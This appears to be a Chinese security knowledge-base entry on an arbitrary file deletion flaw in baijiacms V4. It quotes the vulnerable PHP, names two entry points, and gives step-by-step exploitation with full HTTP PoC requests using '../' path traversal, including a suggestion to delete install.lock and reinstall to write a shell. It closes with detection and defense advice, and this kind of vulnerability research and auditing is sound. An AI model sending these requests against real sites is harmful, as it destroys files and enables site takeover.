---
id: web-generic-file-inclusion-baijiacms-file-delete-path-traversal-unlink
title: baijiacms file_delete 相对路径直拼 attachment/ 后 unlink：uploader op=remove 与分类 thumb_old 两处入口任意文件删除
type: scenario
domain: web
path: web/generic/file-inclusion
technique: baijiacms-file-delete-relative-path-traversal
aliases:
- baijiacms 任意文件删除
- file_delete 路径穿越
- thumb_old 删除文件
- uploader op=remove
- baijiacms unlink 穿越
tags:
- php
- baijiacms
- file-delete
- arbitrary-file-deletion
- path-traversal
- unlink
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V856
  verified_at: '2026-11-16T11:25:19+08:00'
  notes: 已对照原文全文与51张截图核对：SYSTEM_WEBROOT=WEB_ROOT、uploader op=remove 与 category op=post thumb_old 两处入口及两段 PoC 截图一致；file.php 第三处调用参数来自 PDO 查询、不可控的描述正确；已修正 $_GPC 取值来源表述；未验证 uploader 入口是否必须登录
---

## 一句话结论

baijiacms 的 `file_delete($file_relative_path)` 在本地附件模式下把外部传入的相对路径直接拼成 `SYSTEM_WEBROOT.'/attachment/'.$file_relative_path` 后交给 `is_file()`/`unlink()`，全程不校验 `../`；附件接口 `mod=mobile&do=util&act=uploader&op=remove&file=../test.txt` 和后台分类编辑的 `thumb_old=../test.txt` 两处入口都能把参数原样送进该函数，实现任意文件删除。

## 原理

- **sink 代码**（includes/baijiacms/common.inc.php 的 `file_delete`）：本地附件模式（`system_isnetattach` 为空、即后台「远程附件」选本地）时走 else 分支：

  ```php
  function file_delete($file_relative_path) {
      if (empty($file_relative_path)) { return true; }
      $settings = globaSystemSetting();
      if (!empty($settings['system_isnetattach'])) {
          // FTP / 阿里云 OSS 分支
      } else {
          if (is_file(SYSTEM_WEBROOT . '/attachment/' . $file_relative_path)) {
              unlink(SYSTEM_WEBROOT . '/attachment/' . $file_relative_path);
              return true;
          }
      }
      return true;
  }
  ```

  `SYSTEM_WEBROOT` 定义为 `WEB_ROOT`。`$file_relative_path` 不做 `../` 过滤、不做 `realpath` 前缀比较，`attachment/../test.txt` 经 `is_file` 正常解析为站点根下的 `test.txt` 并被 `unlink` 删除；继续叠加 `../` 可删除站点根目录之外的 Web 进程可写文件。
- **入口一：uploader.php**（system/eshop/core/mobile/util/uploader.php 第 47-49 行）：

  ```php
  } elseif ($operation == 'remove') {
      $file = $_GPC['file'];
      file_delete($file);
      show_json(1);
  }
  ```

  `$_GPC['file']` 取自 GET/POST 合并数组（`$_GPC` 即 `$_GP`；仅经 stripslashes/htmlspecialchars 处理，`../` 不受影响），无路径过滤，直接进入 `file_delete`。路由参数为 `m=eshop&mod=mobile&do=util&act=uploader&op=remove`。
- **入口二：分类编辑**（system/eshop/core/web/shop/category.php 第 127 行）：`op=post` 且带非空 `id`（更新已有分类）时执行 `file_delete($_GPC['thumb_old'])`，`thumb_old` 来自表单，同样无过滤。
- **同函数第三个调用点不可利用**（system/public/class/web/file.php 第 71 行）：`file_delete($media['attachment'])` 的 `$media` 是按 `id=intval($_GPC['id'])` 经 PDO 预处理从 `core_attachment` 表查出的记录，攻击者无法把 `../` 写进 `attachment` 字段，属于不可控数据，审计时不要误报。
- 为什么危害成立：删除路径完全可控，可删 `install.lock`（触发重装流程）、`.htaccess`、配置文件、其它站点/共享目录文件；删除动作不校验文件所有权与目录前缀。

## 触发条件

- 目标为 baijiacms V4，附件为本地存储模式（默认配置，`system_isnetattach` 为空）。
- Web 进程对目标文件有删除权限，且目标文件真实存在（`is_file` 为真才执行 `unlink`）。
- 入口一 uploader.php 位于前台 eshop mobile 模块，构造请求时需带站点会话 Cookie（实测请求带 PHPSESSID，是否必须登录未验证）；入口二需要已登录后台管理员。
- 系统未对 `attachment/` 之外的删除做额外 open_basedir/权限限制。

## 利用步骤

1. 入口一：在站点根目录放一个测试文件（或直接选已有文件），发送：

   ```http
   GET /baijiacms4/index.php?m=eshop&mod=mobile&do=util&act=uploader&op=remove&file=../test.txt HTTP/1.1
   Host: target
   Cookie: PHPSESSID=<站点会话>
   ```

   响应 `{"status":1}`，站点根目录 `test.txt` 消失；改 `file=../../xxx` 可删站点上级目录文件。
2. 入口二：登录后台，进入商品分类管理，编辑任意分类并抓包，在原 POST 表单中补充 `id=<分类id>` 与 `thumb_old=../test.txt`，提交后文件被删除（响应为分类保存成功页面）。
3. 按需把 `../` 叠加到目标文件（如 `../../install.lock`、`../../config/config.php`），或删除同级站点文件。

## PoC

```http
GET /baijiacms4/index.php?m=eshop&mod=mobile&do=util&act=uploader&op=remove&file=../test.txt HTTP/1.1
Host: target
Cookie: PHPSESSID=<站点会话>

HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
{"status":1}
```

```http
POST /baijiacms4/index.php?mod=site&act=category&op=post&do=shop&m=eshop&beid=2 HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryX

------WebKitFormBoundaryX
Content-Disposition: form-data; name="id"

2
------WebKitFormBoundaryX
Content-Disposition: form-data; name="catename"

123
------WebKitFormBoundaryX
Content-Disposition: form-data; name="thumb_old"

../test.txt
------WebKitFormBoundaryX--
```

（`thumb_old` 与 `id` 必须同时提供，`id` 非空才进入更新分支并调用 `file_delete`。）

## 变体与关联

- 同一 sink 的三个调用点中，只有 uploader.php 与 category.php 的参数可控；file.php 的 `$media['attachment']` 来自数据库，不能穿越。
- 删除 `install.lock` 后可尝试重装写配置/写 shell；删除 `.htaccess`、缓存或权限文件可配合其它漏洞二次利用。
- 通用审计要点：全项目搜索 `unlink(`/`file_delete(`/`rmdir(`，回溯参数是否直接来自 `$_GPC`、是否做 `realpath` 前缀校验；只做 `is_file` 不能阻止 `../`。
- 同类案例：[[web-generic-file-inclusion-bosscms-ueditor-delete-path-traversal-unlink]]、[[web-generic-file-inclusion-lmxcms-file-delete-fid-path-unlink]]、[[web-php-luckmall-admin-file-delete-filepaths-traversal-unlink]]。

## 检测与防御

- 检测：`op=remove` 的 `file` 参数或分类表单的 `thumb_old` 中出现 `../`；`attachment/` 之外文件异常消失；响应 `{"status":1}` 后目标文件不存在。
- 防御：删除前用 `realpath()` 归一化并校验结果必须位于 `attachment/` 目录内；禁止参数包含 `..` 与空字节；改用「附件 ID 查库取路径」而不是客户端传相对路径；`attachment/` 与站点根目录分盘/降权，Web 进程仅保留附件目录写权限。
